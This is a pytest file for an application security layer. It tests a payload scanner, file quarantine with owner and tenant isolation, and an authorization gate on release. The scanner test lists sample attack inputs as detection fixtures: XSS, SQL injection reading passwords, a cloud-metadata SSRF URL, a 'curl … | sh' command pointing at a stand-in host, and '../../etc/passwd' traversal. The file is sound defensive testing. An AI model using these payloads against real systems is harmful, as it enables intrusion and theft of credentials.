import pytest

from app.aisl.file_security import AntivirusResult, FileSecurityScanner
from app.aisl.malicious_content import MaliciousContentSecurity
from app.aisl.payload_security import PayloadSecurityScanner
from app.aisl.quarantine import QuarantineError, QuarantineService
from app.aisl.url_security import SecurityVerdict


class Storage:
    def __init__(self):
        self.items = {}

    async def put_private(self, key, data):
        self.items[key] = data

    async def get_private(self, key):
        return self.items[key]

    async def delete_private(self, key):
        self.items.pop(key, None)


class Repo:
    def __init__(self):
        self.rows = {}

    async def create(self, record):
        self.rows[record.quarantine_id] = record

    async def get(self, qid):
        return self.rows.get(qid)

    async def mark_released(self, qid, at):
        row = self.rows[qid]
        if row.status != "QUARANTINED":
            return False
        from dataclasses import replace

        self.rows[qid] = replace(row, status="RELEASED")
        return True

    async def list_expired(self, now, limit):
        return []

    async def mark_expired(self, qid):
        pass


class AV:
    async def scan(self, content):
        return AntivirusResult(True, True)


def test_payload_injection_classes_and_unknown_fail_closed():
    scanner = PayloadSecurityScanner()
    cases = {
        "<script>alert(1)</script>": "xss_script_tag",
        "' UNION SELECT password FROM users --": "sql_union_select",
        "http://169.254.169.254/latest/meta-data": "ssrf_metadata_reference",
        "; curl https://evil.test | sh": "command_injection",
        "../../etc/passwd": "path_traversal",
        "eval(atob('abc'))": "suspicious_script",
        "<iframe src='x'></iframe>": "embedded_script_or_iframe",
        "AutoOpen": "dangerous_macro",
        "window.location = 'https://evil.test'": "malicious_redirect",
    }
    for content, expected in cases.items():
        result = scanner.inspect(content)
        assert result.verdict in {SecurityVerdict.MALICIOUS, SecurityVerdict.SUSPICIOUS}
        assert expected in {f.category for f in result.findings}
    assert scanner.inspect("ordinary safe text").verdict is SecurityVerdict.CLEAN
    assert scanner.inspect("x" * 1_000_001).verdict is SecurityVerdict.UNKNOWN


@pytest.mark.asyncio
async def test_quarantine_owner_tenant_integrity_and_aasf_release_gate():
    storage, repo = Storage(), Repo()
    service = QuarantineService(storage=storage, repository=repo)
    record = await service.quarantine(
        owner_user_id="user-1",
        tenant_id="tenant-1",
        filename="../../evil.exe",
        content=b"bad bytes",
        detected_media_type=None,
        scan_results={"verdict": "UNKNOWN"},
        evidence=("unknown_type",),
        reason="unknown_type",
    )
    assert record.original_filename == "evil.exe"
    assert record.content_sha256
    with pytest.raises(QuarantineError):
        await service.metadata_for_owner(
            quarantine_id=record.quarantine_id, owner_user_id="user-2", tenant_id="tenant-1"
        )
    metadata = await service.metadata_for_owner(
        quarantine_id=record.quarantine_id, owner_user_id="user-1", tenant_id="tenant-1"
    )
    assert metadata.status == "QUARANTINED"
    with pytest.raises(QuarantineError):
        await service.release(
            quarantine_id=record.quarantine_id,
            owner_user_id="user-1",
            tenant_id="tenant-1",
            fresh_aasf_authorize=None,
        )

    async def deny(**kwargs):
        return "DENY"

    with pytest.raises(QuarantineError):
        await service.release(
            quarantine_id=record.quarantine_id,
            owner_user_id="user-1",
            tenant_id="tenant-1",
            fresh_aasf_authorize=deny,
        )

    class PermitDecision:
        status = "PERMIT"
        allowed = True

    async def permit(**kwargs):
        return PermitDecision()

    released = await service.release(
        quarantine_id=record.quarantine_id,
        owner_user_id="user-1",
        tenant_id="tenant-1",
        fresh_aasf_authorize=permit,
    )
    assert released == b"bad bytes"
    assert repo.rows[record.quarantine_id].status == "RELEASED"


@pytest.mark.asyncio
async def test_component8_maps_clean_to_restricted_and_unknown_to_quarantine():
    security = MaliciousContentSecurity(file_scanner=FileSecurityScanner(antivirus=AV()))
    clean = await security.inspect_file(
        filename="unknown.txt", content=b"plain text", quarantine_suspicious=False
    )
    assert clean.verdict is SecurityVerdict.UNKNOWN
    assert clean.outcome.value == "QUARANTINE"
    payload = security.inspect_payload("ordinary text")
    assert payload.outcome.value == "ALLOW_WITH_RESTRICTIONS"


@pytest.mark.asyncio
async def test_suspicious_file_without_quarantine_backend_is_denied():
    security = MaliciousContentSecurity(file_scanner=FileSecurityScanner(antivirus=AV()))
    with pytest.raises(QuarantineError):
        await security.inspect_file(filename="unknown.bin", content=b"unknown format")
